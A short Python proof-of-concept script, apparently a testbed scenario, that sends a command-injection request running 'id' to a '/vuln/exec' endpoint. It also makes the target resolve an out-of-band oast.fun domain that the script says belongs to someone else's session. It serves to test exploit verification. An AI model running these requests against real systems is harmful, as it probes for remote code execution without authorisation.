"""Testbed scenario oob-foreign: makes the target hit an OOB ID baked into the PoC (someone else's session)."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

print(get("/vuln/dns", name="c9x2kforeign.oast.fun"))
print(get("/vuln/exec", cmd="id"))
